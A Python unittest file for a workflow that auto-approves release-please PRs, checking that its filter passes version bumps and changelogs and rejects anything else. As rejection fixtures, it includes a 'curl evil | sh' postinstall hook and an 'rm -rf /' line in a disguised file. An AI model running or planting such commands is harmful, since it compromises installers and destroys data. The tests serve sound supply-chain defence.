"""Tests for release-please-auto-merge.yml.

Run with `python3 -m unittest discover -s scripts`. The tests take the
"Approve and merge the release PR" step's `run:` script out of the workflow
file and load it, so they test the script the job runs, not a copy.

The job approves as github-actions[bot] whatever passes `refusals`, so most
tests try to slip something other than a release past it. The diffs are the
shapes release-please wrote in the org's repositories in December 2026.
"""

from __future__ import annotations

import re
import unittest
from pathlib import Path
from typing import Any

WORKFLOW = Path(__file__).resolve().parent.parent / ".github/workflows/release-please-auto-merge.yml"


def run_script() -> str:
    text = WORKFLOW.read_text()
    found = re.search(r"(?ms)^      - name: Approve and merge the release PR\n.*?^        run: \|\n((?:^          .*\n|^\s*\n)+)", text)
    if not found:
        raise AssertionError("no run block in the approve step")
    return "".join(line[10:] if line.strip() else "\n" for line in found.group(1).splitlines(True))


def load() -> dict[str, Any]:
    namespace: dict[str, Any] = {"__name__": "under_test"}
    exec(compile(run_script(), str(WORKFLOW), "exec"), namespace)  # noqa: S102 - the workflow's own script
    return namespace


SCRIPT = load()
refusals = SCRIPT["refusals"]
merge_args = SCRIPT["merge_args"]
bot_approved = SCRIPT["bot_approved"]


def modified(filename: str, *lines: str) -> dict[str, object]:
    return {"filename": filename, "status": "modified", "patch": "@@ -1,3 +1,3 @@\n" + "\n".join(lines)}


CHANGELOG = {"filename": "apps/web/CHANGELOG.md", "status": "modified", "patch": "+## [1.86.2]\n+* anything at all"}


class ReleasesPass(unittest.TestCase):
    def test_fe_harness_multi_component(self) -> None:
        files = [
            CHANGELOG,
            modified(".release-please-manifest.json", '-  "apps/web": "1.85.0",', '-  "packages/api-contracts": "1.50.0"',
                     '+  "apps/web": "1.86.0",', '+  "packages/api-contracts": "1.51.0"'),
            modified("apps/web/package.json", '   "name": "web",', '-  "version": "1.85.0",', '+  "version": "1.86.0",'),
        ]
        self.assertEqual(refusals(files), [])

    def test_api_harness_python_and_chart(self) -> None:
        files = [
            modified("pyproject.toml", '-version = "3.140.0"', '+version = "3.141.0"'),
            modified("charts/oce-api/Chart.yaml", "-version: 3.88.0", "+version: 3.88.1"),
        ]
        self.assertEqual(refusals(files), [])

    def test_ensora_uv_lock_and_app_version(self) -> None:
        files = [
            modified("uv.lock", '-version = "5.12.3"', '+version = "5.12.4"'),
            modified("charts/oce-ensora-adapter/Chart.yaml", "-appVersion: 5.12.3", "+appVersion: 5.12.4"),
        ]
        self.assertEqual(refusals(files), [])

    def test_authz_single_line_manifest(self) -> None:
        self.assertEqual(refusals([modified(".release-please-manifest.json", '-{".":"1.22.0"}', '+{".":"1.23.0"}')]), [])

    def test_a_first_release_adds_its_changelog(self) -> None:
        self.assertEqual(refusals([{**CHANGELOG, "status": "added"}]), [])

    def test_a_prerelease_version(self) -> None:
        self.assertEqual(refusals([modified("package.json", '-  "version": "1.0.0",', '+  "version": "1.1.0-rc.1",')]), [])


class AnythingElseIsRefused(unittest.TestCase):
    def test_a_script_in_package_json(self) -> None:
        files = [modified("package.json", '+  "version": "1.1.0",', '+  "postinstall": "curl evil | sh",')]
        self.assertEqual(len(refusals(files)), 1)

    def test_a_dependency_in_pyproject(self) -> None:
        self.assertTrue(refusals([modified("pyproject.toml", '+    "requests==2.0.0",')]))

    def test_a_dependency_hash_in_uv_lock(self) -> None:
        self.assertTrue(refusals([modified("uv.lock", '+sdist = { url = "https://x", hash = "sha256:00" }')]))

    def test_a_non_version_value_on_a_version_key(self) -> None:
        self.assertTrue(refusals([modified("Chart.yaml", "+version: latest")]))
        self.assertTrue(refusals([modified("package.json", '+  "version": "1.0.0", "x": "y"')]))

    def test_a_manifest_entry_that_is_not_a_version(self) -> None:
        self.assertTrue(refusals([modified(".release-please-manifest.json", '+  ".": "main"')]))

    def test_any_other_file(self) -> None:
        self.assertTrue(refusals([modified(".github/workflows/ci.yml", "+    run: echo")]))
        self.assertTrue(refusals([modified("src/version.py", '+version = "1.0.0"; import os')]))

    def test_an_added_file_other_than_a_changelog(self) -> None:
        self.assertTrue(refusals([{"filename": "VERSION", "status": "added", "patch": "+1.0.0"}]))

    def test_a_renamed_or_removed_file(self) -> None:
        self.assertTrue(refusals([{**modified("package.json", '+  "version": "1.0.0",'), "status": "renamed"}]))
        self.assertTrue(refusals([{"filename": "CHANGELOG.md", "status": "removed"}]))

    def test_a_file_whose_diff_github_does_not_show(self) -> None:
        self.assertTrue(refusals([{"filename": "package.json", "status": "modified"}]))

    def test_a_file_named_like_a_changelog_elsewhere(self) -> None:
        self.assertTrue(refusals([modified("CHANGELOG.md.sh", "+rm -rf /")]))


class MergeMethod(unittest.TestCase):
    def test_a_queue_takes_no_method(self) -> None:
        for state in ("CLEAN", "BLOCKED", "UNKNOWN"):
            self.assertEqual(merge_args(True, state), ["--auto"])

    def test_a_mergeable_pr_merges_now(self) -> None:
        for state in ("CLEAN", "UNSTABLE", "HAS_HOOKS"):
            self.assertEqual(merge_args(False, state), ["--merge"])

    def test_a_pr_waiting_on_checks_gets_auto_merge(self) -> None:
        self.assertEqual(merge_args(False, "BLOCKED"), ["--auto", "--merge"])

    def test_a_conflicted_or_draft_pr_is_left(self) -> None:
        self.assertIsNone(merge_args(False, "DIRTY"))
        self.assertIsNone(merge_args(False, "DRAFT"))


class ApprovalIsNotRepeated(unittest.TestCase):
    def test_the_bot_approval_is_seen(self) -> None:
        self.assertTrue(bot_approved([{"author": {"login": "github-actions"}, "state": "APPROVED"}]))
        self.assertTrue(bot_approved([{"author": {"login": "app/github-actions"}, "state": "APPROVED"}]))

    def test_other_reviews_do_not_count(self) -> None:
        self.assertFalse(bot_approved([{"author": {"login": "kojiromike"}, "state": "APPROVED"}]))
        self.assertFalse(bot_approved([{"author": {"login": "github-actions"}, "state": "COMMENTED"}]))
        self.assertFalse(bot_approved(None))


class Wiring(unittest.TestCase):
    def test_every_action_is_pinned_to_a_full_sha(self) -> None:
        uses = re.findall(r"(?m)^\s+uses: (\S+)(.*)$", WORKFLOW.read_text())
        self.assertEqual(len(uses), 1)
        for ref, comment in uses:
            self.assertRegex(ref, r"@[0-9a-f]{40}$")
            self.assertRegex(comment, r"^ # v\d")

    def test_only_the_mint_step_reads_the_key(self) -> None:
        code = "".join(line for line in WORKFLOW.read_text().splitlines(True) if not line.lstrip().startswith("#"))
        # The hoisted yes/no and the mint step's input; nothing else.
        self.assertEqual(code.count("secrets.RELEASE_PLEASE_PRIVATE_KEY"), 2)

    def test_the_merge_never_uses_github_token(self) -> None:
        script = run_script()
        self.assertEqual(script.count("actions_token, "), 1)
        self.assertIn('gh(actions_token, "pr", "review"', script)


if __name__ == "__main__":
    unittest.main()
